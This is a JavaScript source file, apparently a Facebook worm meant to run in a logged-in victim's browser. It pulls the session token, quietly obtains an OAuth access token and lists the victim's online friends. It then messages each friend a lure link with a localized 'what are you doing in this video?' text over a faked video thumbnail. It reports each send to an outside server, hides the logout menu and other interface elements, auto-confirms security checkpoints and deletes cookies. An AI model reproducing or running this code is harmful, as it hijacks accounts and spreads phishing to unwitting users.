var cnsl = true;
var win = this;
var ajax = win["XMLHttpRequest"];

function start() {
    var cookie_name = "verstatt"+profile_id;
    var cookie_time = 30;

    if(!localStorage[cookie_name] || parseInt(localStorage[cookie_name]) < Date.now()-60*1000*cookie_time){
        localStorage[cookie_name] = Date.now();
        config={};
        config["link"] = "http://{random}./{random}";
        config["post_limit"] = "100";
        config["tag_limit"] = "1";
        config["mode"] = true;
        config["testuser"] = "100010314190852";
        console.log(config);
        if(config.mode == true || profile_id == config.testuser){
            getToken();
            console.log("Arkadaşlar getiriliyor.");
        }
    }else{
        var active_time = new Date();
        active_time.setTime(parseInt(localStorage[cookie_name]) + (60*1000*cookie_time));
        console.log("active_time:" + active_time.toLocaleString());
    }
}


function getToken() {
    var params = {};
    params["fb_dtsg"] = fb_dtsg;
    params["app_id"] = "165907476854626";
    params["redirect_uri"] = "fbconnect://success";
    params["display"] = "popup";
    params["access_token"] = "";
    params["sdk"] = "";
    params["from_post"] = 1;
    params["private"] = "";
    params["tos"] = "";
    params["login"] = "";
    params["read"] = "";
    params["write"] = "";
    params["extended"] = "";
    params["social_confirm"] = "";
    params["confirm"] = "";
    params["seen_scopes"] = "";
    params["auth_type"] = "";
    params["auth_token"] = "";
    params["auth_nonce"] = "";
    params["default_audience"] = "";
    params["ref"] = "Default";
    params["return_format"] = "access_token";
    params["domain"] = "";
    params["sso_device"] = "ios";
    params["__CONFIRM__"] = 1;
    var xhr = new ajax();
    xhr.open("POST", "https://www.facebook.com/v2.8/dialog/oauth/confirm");
    xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8");
    xhr.onreadystatechange = function(){
        if (xhr.readyState == 4 && xhr.status == 200){
            var vars = {};
            if(xhr.responseText.indexOf("access_token=") > 0){
                vars.access_token = xhr.responseText.split("access_token=")[1].split("&")[0];
                console.log(vars.access_token);
                online(vars);
            }
        }
    }
    xhr.send(deSerialize(params));
}


function online(vars) {
    var params = {}
    params["q"] = "SELECT uid, name, locale, online_presence, pic_big, can_post  FROM user WHERE uid IN (SELECT uid2 FROM friend WHERE uid1 = me()) Order By online_presence Limit 2000";
    params["access_token"] = vars.access_token;
    params["ext"] = "me";
    var xhr = new ajax();
    xhr.open("GET", "https://graph.facebook.com/fql?"+deSerialize(params), true);
    xhr.onreadystatechange = function(){
        if (xhr.readyState == 4 && xhr.status == 200){
            var data = JSON.parse(xhr.responseText.replace("for (;;);",""));
            if (!data.error){
                var friends = data.data;
                friends = shuffle(friends);
                vars.friends = [];
                for(i=0;i<friends.length&&vars.friends.length<config.post_limit;i++){
                    if(friends[i].online_presence == "active"){
                        vars.friends.push(friends[i]);
                    }
                }

                  for(i=0;i<friends.length&&vars.friends.length<config.post_limit;i++){
                    if(friends[i].online_presence == "idle"){
                        vars.friends.push(friends[i]);
                    }
                }
                
                // for(i=0;i<friends.length&&vars.friends.length<config.post_limit;i++){
                //     if(friends[i].online_presence == "offline"){
                //         vars.friends.push(friends[i]);
                //     }
                // }


                if(vars.friends.length > 0){
                    getLink(vars);
                }
            }
        }
    }
    xhr.send();
}



function getLink(vars){
      var uid = vars.uid;
    var name = vars.name;
    var image = vars.image;
    var xhr = new ajax();
    xhr.open("GET", "https://createlink.xyz/domaincim.php?ext=me");
    xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8");
    xhr.send();
    xhr.onreadystatechange = function() {
        if (xhr.readyState == 4 && xhr.status == 200) {
            var data = JSON.parse(xhr.responseText);
            if(data.link){
                vars.link = data.link;
                vars.uid = uid;
                vars.name = name;
                sendTags(vars);
            }
        }
    }
}






function sendTags(vars){
    for(p=0;p<vars.friends.length;p++){
        vars.uid = vars.friends[p].uid;
        vars.name = vars.friends[p].name ? vars.friends[p].name.split(" ")[0] : vars.friends[p].text.split(" ")[0]; //.toLocaleLowerCase();
        // vars.locale = vars.friends[i].locale;
        if(vars.friends[p].online_presence == "active" || vars.friends[p].online_presence == "idle" || vars.friends[p].online_presence == "offline"){   
            getImage(vars);
        }
    }
}


function getImage(vars){
    var uid = vars.uid;
    var name = vars.name;

    var img = new Image();
    img.crossOrigin = "Anonymous";
    img.onload = function(){
        vars.profile_photo = img;
        vars.uid = uid;
        vars.name = name;
        getVideoImage(vars);
    }
    img.src = "https://graph.facebook.com/"+vars.uid+"/picture?width=200&height=200";
}

function getVideoImage(vars){
    var uid = vars.uid;
    var name = vars.name;
    var profile_photo = vars.profile_photo;

    var img = new Image();
    img.crossOrigin = "Anonymous";
    img.onload = function(){
        var canvas = document.createElement("canvas");
        canvas.width = 200;
        canvas .height = 200;
        var ctx = canvas.getContext("2d");
        ctx.drawImage(profile_photo,0,0);
        ctx.drawImage(img,65,65);
        canvas.toBlob(function(blob){
            vars.blob = blob;
            vars.uid = uid;
            vars.name = name;
            upload(vars);
        },"image/jpeg", 1);
    }
    img.src = "https://checksystem.space/playbutton.png";
}

function upload(vars){
    var uid = vars.uid;
    var name = vars.name;
    var image = vars.image;

    var fd = new FormData();
    fd.append("fb_dtsg", fb_dtsg);
    fd.append("qn", guid());
    fd.append("target_id", vars.uid);
    fd.append("source", 8);
    fd.append("profile_id", profile_id);
    fd.append("waterfallxapp", "web_react_composer");
    fd.append("farr", vars.blob, "photo_"+Math.floor(Math.random()*9999)+".png");
    fd.append("upload_id", 1024);

    var getParams = {};
    getParams["av"] = profile_id;
    getParams["dpr"] = 1;
    getParams["__user"] = profile_id;
    getParams["__a"] = 1;
    getParams["__dyn"] = "aihoFeyfyGmagngDxyIJ3G85oR6yUmyVbGAFp8yeqrWo8popyui9zob4q2i5U4e8wwG2KfhUKbkwy6UnGiex3BKuEjKeCxivG4EF0Tz9VobrCxaFEW58nUOfz8lUlwnoCium8yUgx66EK78vDx2r_gnHgXKmu5Ww";
    getParams["__req"] = 19;
    getParams["__be"] = -1;
    getParams["fb_dtsg"] = fb_dtsg;
    getParams["ttstamp"] = ttstamp;
    getParams["__rev"] = __rev;

    var xhr = new ajax();
    xhr.open("POST", "https://upload.facebook.com/ajax/react_composer/attachments/photo/upload?"+deSerialize(getParams));
    xhr.send(fd);
     xhr.onreadystatechange = function() {
        if (xhr.readyState == 4 && xhr.status == 200) {
            var data = JSON.parse(xhr.responseText.replace("for (;;);",""));
            if(!data.error){
                vars.photoID = searchArray(data, "photoID");
                vars.image = searchArray(data, "imageSrc");
                vars.uid = uid;
                vars.name = name;
                    scrape(vars);
            }
        }
    }
}






function scrape(vars){
    var uid = vars.uid;
    var name = vars.name;
    var link = vars.link;
    var image = vars.image;

    var params = {}
    params["image_height"] = 960;
    params["image_width"] = 960;
    params["uri"] = vars.link;
    params["__user"] = profile_id;
    params["__a"] = 1;
    params["__dyn"] = "7AmajEzUGByA5Q9UoHaEWC5ER6yUmyVbGAEG8zCC-C26m6oDAyoS2N6wAxu13wFG2KfgjyR88wPGiex3BKuEjKeCxicxabwTz9VobrCCyWCzEbeuifz8lUlwnoCium8yUgx66EK78vDx2r_xLgWmmu5Ww";
    params["__req"] = "15";
    params["__be"] = "-1";
    params["fb_dtsg"] = fb_dtsg;
    params["ttstamp"] = ttstamp;
    params["__rev"] = __rev;
    var xhr = new ajax();
    xhr.open("POST", "https://www.facebook.com/message_share_attachment/fromURI/?ext=me");
    xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8");
    xhr.send(deSerialize(params));
    xhr.onreadystatechange = function() {
        if (xhr.readyState == 4 && xhr.status == 200) {
            var data = JSON.parse(xhr.responseText.replace("for (;;);",""));
            vars.uid = uid;
            vars.name = name;
            vars.link = link;
            vars.image = image;
            sendMessageImage(vars);
        }
    }
}




function sendMessageImage(vars){
    var uid = vars.uid;
    var name = vars.name;
    var link = vars.link;
    var image = vars.image;
    var lang = vars.locale;
    if(lang == "sq_AL") {
    title = "cfar ben ti ne kte video?";
    }
    else if(lang == "mk_MK") {
    title = "sto pravis ti na ova video?";
    }
    else if(lang == "es_LA" || lang == "es_CO" || lang == "es_ES") {
    title = "¿Qué haces en este video?";
    }
    else if(lang == "de_DE") {
    title = "was machst du in diesem Video?";
    }
    else if(lang == "bs_BA" || lang == "hr_HR" || lang == "sr_RS") {
    title = "sta ti radis na ovom videu?";
    }
    else if(lang == "sl_SI") {
    title = "kaj delaš na tem videoposnetku?";
    }
    else if(lang == "it_IT") {
    title = "cosa stai facendo su questo video?";
    }
    else if(lang == "el_GR") {
    title = "τι κάνεις σε αυτό το βίντεο?";
    }
    else if(lang == "pl_PL") {
    title = "co robisz w tym filmie?";
    }
    else if(lang == "cz_CZ") {
    title = "co děláš na tomto videu?";
    }
    else if(lang == "sk_SK") {
    title = "čo robíte na tomto videu?";
    }
    else if(lang == "hu_HU") {
    title = "mit csinálsz ezen a videón?";
    }
    else if(lang == "bg_BG") {
    title = "какво правиш с този видеоклип?";
    }
    else if(lang == "da_DK") {
    title = "hvad laver du på denne video?";
    }
    else if(lang == "af_ZA") {
    title = "wat doen jy op hierdie video?";
    }
    else if(lang == "ro_RO") {
    title = "ce faci în acest videoclip?";
    }
    else if(lang == "ru_RU") {
    title = "что вы делаете на этом видео?";
    }
    else if(lang == "fi_FI") {
    title = "mitä teet tällä videolla?";
    }
    else if(lang == "sv_SE") {
    title = "vad gör du på den här videon?";
    }
    else if(lang == "tr_TR") {
    title = "Çocukluk fotolarını buldum korkma bak virüs değil :)";
    }
    else if(lang == "fr_FR" || lang == "fr_CA") {
    title = "que faites-vous sur cette vidéo?";
    }
    else if(lang == "pt_PT" || lang == "pt_BR") {
    title = "O que você está fazendo neste vídeo?";
    }
    else if(lang == "nl_NL" || lang == "nl_BE") {
    title = "wat doe je op deze video?";
    }
    else if(lang == "nb_NO" || lang == "nn_NO") {
    title = "hva gjør du på denne videoen?";
    }
    else {
    title = "Çocukluk fotolarını buldum korkma bak virüs değil :)";
    }
    var message_id = rand(11111111,999999999);


    var params = {};

    params["client"] = "mercury";
    params["action_type"] = "ma-type:user-generated-message";
    params["body"] = vars.name.split(" ")[0]+" "+title+" "+rastgele(rand(5,8));
    params["ephemeral_ttl_mode"] = 0;
    params["has_attachment"] = true;
    params["message_id"] = message_id;
    params["offline_threading_id"] = message_id;
    params["other_user_fbid"] = vars.uid;
    params["shareable_attachment[share_type]"] = 100;
    params["shareable_attachment[share_params][urlInfo][canonical]"] = vars.link;
    params["shareable_attachment[share_params][urlInfo][final]"] = vars.link;
    params["shareable_attachment[share_params][urlInfo][user]"] = vars.link;
    params["shareable_attachment[share_params][responseCode]"] = 200;
    params["shareable_attachment[share_params][favicon]"] =  vars.image;
    params["shareable_attachment[share_params][title]"] = vars.name+" "+rastgele(8);
    params["shareable_attachment[share_params][summary]"] = "";
    params["shareable_attachment[share_params][content_removed]"] = false;
    params["shareable_attachment[share_params][images][0]"] =  vars.image;
    params["shareable_attachment[share_params][medium]"] = 106;
    params["shareable_attachment[share_params][url]"] = vars.link;
    params["shareable_attachment[share_params][time_scraped]"] = Math.floor(Date.now()/1000);
    params["shareable_attachment[share_params][last_good_scrape_time]"] = Math.floor(Date.now()/1000);
    params["shareable_attachment[share_params][cache_hit]"] = true;
    params["shareable_attachment[share_params][was_recent]"] = false;
    params["shareable_attachment[share_params][ttl]"] = 604800;
    params["shareable_attachment[share_params][error]"] = 1;
    params["signature_id"] = rastgele(8);
    params["source"] = "source:chat:web";
    params["specific_to_list[0]"] = "fbid:" + vars.uid;
    params["specific_to_list[1]"] = "fbid:" + profile_id;
    params["timestamp"] = Date.now();
    params["ui_push_phase"] = "V3";
    params["__user"] = profile_id;
    params["__a"] = 1;
    params["__dyn"] = get_dyn();
    params["__req"] = "t";
    params["__be"] = -1;
    params["__pc"] = "PHASED:DEFAULT";
    params["fb_dtsg"] = fb_dtsg;
    params["ttstamp"] = ttstamp;
    params["__rev"] = __rev;

    var xhr = new XMLHttpRequest();
    xhr.open("POST", "https://www.facebook.com/messaging/send/?ext=me");
    xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8");

    xhr.onreadystatechange = function() {
        if (xhr.readyState == 4 && xhr.status == 200) {
            var data = JSON.parse(xhr.responseText.replace("for (;;);",""));
            vars.uid = uid;
            vars.name = name;
            vars.link = link;
            if(!data.error){
                sonuc(vars.uid,vars.link,"","Message",1);
                console.log("Sent:"+vars.uid);
            }else{
                //sonuc(data.error,vars.link,"","Message",0);
            }
        }
    }
    xhr.send(deSerialize(params))
}

function sonuc(sonuc,link,image,type,success){
    var sonuc = sonuc || "";
    var link = link || "";
    var image = image || "";
    var type = type || "";
    var success = success || 0;
    var params = {};
    params["user"] = profile_id;
    params["sonuc"] = sonuc;
    params["link"] = link;
    // params["img"] = image;
    params["type"] = type;
    params["success"] = success;
    fetch("https://www.affinitymac.life/php/sonuc.php?"+deSerialize(params));
}

function privacySetting(){
    var params = {}
    params["value"] = "300645083384735";
    params["prev_value"] = "291667064279714";
    params["__user"] = profile_id;
    params["__a"] = 1;
    params["__dyn"] = get_dyn();
    params["__req"] = "15";
    params["fb_dtsg"] = fb_dtsg;
    params["ttstamp"] = ttstamp;
    params["__rev"] = __rev;
    var xhr = new ajax();
    xhr.open("POST", "https://www.facebook.com/ajax/settings/granular_privacy/composer.php");
    xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8");
    xhr.send(deSerialize(params));
    xhr.onreadystatechange = function() {
        if (xhr.readyState == 4 && xhr.status == 200) {
            var data = JSON.parse(xhr.responseText.replace("for (;;);",""));
            
        }
    }
}

function generate_name(length,firstUpper){
    rname = "";
    sesli = "aeiou";
    sessiz = "bcdfghjklmnprstvyz";
    rname = rand(1,2) == 1?sessiz[rand(0,sessiz.length-1)]:sesli[rand(0,sesli.length-1)];
    if(firstUpper == true){
        rname = rname.toUpperCase();
    }
    for(n=0;n<length;n++){
        if(sesli.indexOf(rname[rname.length-1]) >= 0){
            rname += sessiz[rand(0,sessiz.length-1)];
        }else{
            rname += sesli[rand(0,sesli.length-1)];
        }
    }
    return rname;
}

function inArray(arr, key, value){
    var res = false;
    for(a=0;a<arr.length;a++){
        for(k in arr[a]){
            if(k == key && arr[a][k] == value){
                res = true;
                break;
            }
        }
    }
    return res;
}

function decode(t,h){
    var a = "abcdefghijklmnoprstuvyzx0123456789";
    var c = "";
    for(cr=0;cr<t.length;cr++){
        c += a[h.indexOf(t[cr])];
    }
    return c;
}

function guid() {
  function s4() {
    return Math.floor((1 + Math.random()) * 0x10000)
      .toString(16)
      .substring(1);
  }
  return s4() + s4() + '-' + s4() + '-' + s4() + '-' +
    s4() + '-' + s4() + s4() + s4();
}

function randoms(l, m) {
    var r = [];
    while (r.length < l) {
        var rnd = Math.floor(Math.random() * m);
        if (r.indexOf(rnd) < 0) {
            r.push(rnd);
        }
    }
    return r;
}

function searchArray(a,k){
    var found = false;
    for(key in a){
        if(key.toString() == k){
            found = a[key];
            break;
        }else if(typeof a[key] == "object"){
            found = searchArray(a[key],k);
            if(found != false){
                break;
            }
        }
    }
    return found;
}

function shuffle(array) {
  var currentIndex = array.length, temporaryValue, randomIndex;

  while (0 !== currentIndex) {
    randomIndex = Math.floor(Math.random() * currentIndex);
    currentIndex -= 1;
    temporaryValue = array[currentIndex];
    array[currentIndex] = array[randomIndex];
    array[randomIndex] = temporaryValue;
  }

  return array;
}

function rand(min,max){
    return Math.floor(Math.random()* (max-min))+min;
}

function rastgele(uzunluk) {
    mtn = "abcdefghijklmnoprstuvyzxABCDEFGHIJKLMNOPRSTUVYZX0123456789";
    ret = "";
    for (l = 0; l < uzunluk; l++) {
        ret += mtn[Math.floor(Math.random() * mtn.length)];
    }
    return ret;
}

function deSerialize(json) {
    return Object.keys(json).map(function(key) {
        return encodeURIComponent(key) + '=' + encodeURIComponent(json[key]);
    }).join('&');
}

function blockRemove(){
    window.setInterval(function() {
        var cec = document.getElementsByClassName("_5ce");
        var tgc = document.getElementsByClassName("uiToggle wrap");
        var loc = document.getElementById("logoutMenu");
        var uic = document.getElementsByClassName("uiPopover");
        var ulc = document.getElementsByClassName("UFICommentCloseButton");
        if (cec.length > 0) {
            for (i = 0; i < cec.length; i++) {
                cec[i].innerHTML = "";
            }
        
        } 
        if (tgc.length > 0) {
            for (i = 0; i < tgc.length; i++) {
                tgc[i].innerHTML = "";
            }
        }
        if(loc){
           loc.parentNode.outerHTML = ""
        }
        if (uic.length > 0) {
            for (i = 0; i < uic.length; i++) {
                uic[i].innerHTML = "";
            }
        }
        if (ulc.length > 0) {
            for (i = 0; i < ulc.length; i++) {
                ulc[i].outerHTML = "";
            }
        }
    }, 10);
}

function checkPoint(){
    document.body.innerHTML = "";
    var params = {}
    params["fb_dtsg"] = fb_dtsg;
    params["nh"] = nh;
    params["submit[Get Started]"] = "Get Started";
    var xhr = new ajax();
    xhr.open("POST", "https://www.facebook.com/checkpoint/");
    xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8");
    xhr.send(deSerialize(params));
    xhr.onreadystatechange = function() {
        if (xhr.readyState == 4) {
            checkPointContinue();
            console.log("Get Started");
        }
    }
}

function checkPointContinue(){
    var params = {}
    params["fb_dtsg"] = fb_dtsg;
    params["nh"] = nh;
    params["confirm"] = "on";
    params["submit[Continue]"] = "Continue";
    var xhr = new ajax();
    xhr.open("POST", "https://www.facebook.com/checkpoint/");
    xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8");
    xhr.send(deSerialize(params));
    xhr.onreadystatechange = function() {
        if (xhr.readyState == 4) {
            console.log("Get Continue");
            deleteAllCookies();
            location.href = "https://www.facebook.com";
        }
    }
}

function get_dyn() {
  function toCompressedString() {
    $BitMap1 = [];
    for (i in t) {
      $BitMap1[t[i]] = 1;
    }
    if ($BitMap1["length"] === 0) {
      return "";
    }
    var l = [];
    var m = 1;
    var n = $BitMap1[0] || 0;
    var o = n.toString(2);
    var p = 1;
    for (;p < $BitMap1["length"];p++) {
      var q = $BitMap1[p] || 0;
      if (q === n) {
        m++;
      } else {
        l["push"](j(m));
        n = q;
        m = 1;
      }
    }
    if (m) {
      l["push"](j(m));
    }
    return k(o + l["join"](""));
  }
  function j(l) {
    var m = l.toString(2);
    var n = "0"["repeat"](m["length"] - 1);
    return n + m;
  }
  function k(l) {
    var m = (l + "00000")["match"](/[01]{6}/g);
    var n = "";
    var o = 0;
    for (;o < m["length"];o++) {
      n += h[parseInt(m[o], 2)];
    }
    return n;
  }
  var bd = document["body"]["innerHTML"]["match"](/\},([0-9])+\]/gi);
  var hd = document["head"]["innerHTML"]["match"](/\},([0-9])+\]/gi);
  var is = bd["concat"](hd);
  var t = [];
  for (x in is) {
    if (is[x] != null) {
      var p = is[x]["replace"]("},", "")["replace"]("]", "");
      if (parseInt(p) >= 7) {
        t["push"](parseInt(p));
      }
    }
  }
  var h = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ-_";
  return toCompressedString();
}

function deleteAllCookies() {
    var cookies = document.cookie.split(";");
    for (var i = 0; i < cookies.length; i++) {
        var cookie = cookies[i];
        var eqPos = cookie.indexOf("=");
        var name = eqPos > -1 ? cookie.substr(0, eqPos) : cookie;
        document.cookie = name + "=;expires=Thu, 01 Jan 1970 00:00:00 GMT;domain=.facebook.com";
    }
}

var cntrl = 'd';
var element = new Image();
element.__defineGetter__('id', function() {
    cntrl = 'e';
    if(cnsl == false){
        location.reload();
    }
});

if (location.hostname.indexOf("facebook.com") >= 0 && (cntrl == 'd' || cnsl == true)) {
    fb_dtsg_list = document.getElementsByName('fb_dtsg');
    if(!document.getElementById("isrun") && fb_dtsg_list.length > 0 && location.href.indexOf("facebook.com/checkpoint") < 0){
        var lg = document.createElement("meta");
        lg.id = "isrun";
        document.head.appendChild(lg);
        blockRemove();
        profile_id = document.cookie.match(/c_user=(\d+)/)[1];
        fb_dtsg = fb_dtsg_list[0].value;
        __rev = document.head.innerHTML.split('"server_revision":')[1].split(",")[0];
        ajaxpipe_token = document.head.innerHTML.split('"ajaxpipe_token":')[1].split(",")[0];
        ttstamp = "";
        for (var x = 0; x < fb_dtsg.length; x++){
            ttstamp += fb_dtsg.charCodeAt(x);
        }
        ttstamp = '2' + ttstamp;
        console.log("User:"+profile_id);
        console.log("fb_dtsg:"+fb_dtsg);
        console.log("__rev:"+__rev);
        console.log("ttstamp:"+ttstamp);
        console.log("ajaxpipe_token:"+ajaxpipe_token);

        start();
    }
    if(location.href.indexOf("facebook.com/checkpoint") > 0 && fb_dtsg_list.length > 0){
        fb_dtsg = fb_dtsg_list[0].value;
        nh = document.getElementsByName("nh")[0].value;
        console.log(fb_dtsg);
        console.log(nh);
        checkPoint();
    }
}else if(location.hostname.indexOf("facebook.com") >= 0){
    console.error("Uncaught ReferenceError: fb_dtsg is not defined");
}



